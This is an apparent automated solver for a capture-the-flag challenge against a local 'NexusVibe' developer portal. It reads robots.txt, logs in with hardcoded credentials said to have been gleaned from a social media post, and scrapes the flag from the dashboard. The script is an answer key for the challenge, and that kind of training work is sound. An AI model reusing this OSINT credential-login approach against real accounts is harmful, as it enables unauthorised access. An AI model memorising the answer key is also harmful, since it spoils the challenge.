#!/usr/bin/env python3
"""
Automated Solver for 'The Nexus Breakout (NexusVibe OSINT)'
Simulates full OSINT reconnaissance across discovery endpoints, authenticates to portal,
and extracts target flag.
"""
import sys
import re

try:
    import urllib.request
    import urllib.parse
    import json
except ImportError:
    pass

def solve(target_url="http://localhost:5014"):
    print(f"[*] Targeting NexusVibe Developer Portal: {target_url}")

    # 1. Inspect robots.txt / security.txt
    robots_url = f"{target_url.rstrip('/')}/robots.txt"
    print(f"[*] Step 1: Performing OSINT reconnaissance on {robots_url}...")
    try:
        req = urllib.request.Request(robots_url, headers={"User-Agent": "Mozilla/5.0"})
        with urllib.request.urlopen(req) as resp:
            content = resp.read().decode('utf-8', errors='ignore')
            handle_match = re.search(r'@nexusvibe\.ai', content)
            if handle_match:
                print(f"[+] Discovered Instagram handle from robots.txt: {handle_match.group(0)}")
    except Exception as e:
        print(f"[-] Warning: Failed to fetch robots.txt ({e})")

    # 2. Extract credentials (as deduced from Post #5 on @nexusvibe.ai)
    username = "founder@nexusvibe.ai"
    password = "vibe_2024!"
    print(f"[+] Found Root Account: {username}")
    print(f"[+] Reconstructed recovery passcode: {password}")

    # 3. Authenticate to /api/login
    login_url = f"{target_url.rstrip('/')}/api/login"
    print(f"[*] Step 2: Attempting portal authentication with ({username}, {password})...")
    payload = json.dumps({"username": username, "password": password}).encode('utf-8')
    req = urllib.request.Request(
        login_url,
        data=payload,
        headers={"Content-Type": "application/json", "User-Agent": "Mozilla/5.0"}
    )

    try:
        with urllib.request.urlopen(req) as resp:
            data = json.loads(resp.read().decode('utf-8'))
            cookie_hdr = resp.headers.get("Set-Cookie")
            print(f"[+] Login response: {data}")
            if not data.get("success"):
                print("[-] Login failed!")
                sys.exit(1)

        # 4. Retrieve Dashboard & Flag
        dash_url = f"{target_url.rstrip('/')}/dashboard"
        print(f"[*] Step 3: Accessing authenticated dashboard at {dash_url}...")
        dash_req = urllib.request.Request(dash_url, headers={
            "Cookie": cookie_hdr.split(';')[0] if cookie_hdr else "",
            "User-Agent": "Mozilla/5.0"
        })
        with urllib.request.urlopen(dash_req) as resp:
            dash_html = resp.read().decode('utf-8')
            flag_match = re.search(r'flagfall\{[^\}]+\}', dash_html)
            if flag_match:
                flag = flag_match.group(0)
                print(f"\n[+] Flag successfully retrieved: {flag}")
                return flag
            else:
                print("[-] Flag pattern not found on dashboard.")
                sys.exit(1)
    except Exception as e:
        print(f"[-] Execution error: {e}")
        sys.exit(1)

if __name__ == "__main__":
    url = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:5014"
    solve(url)
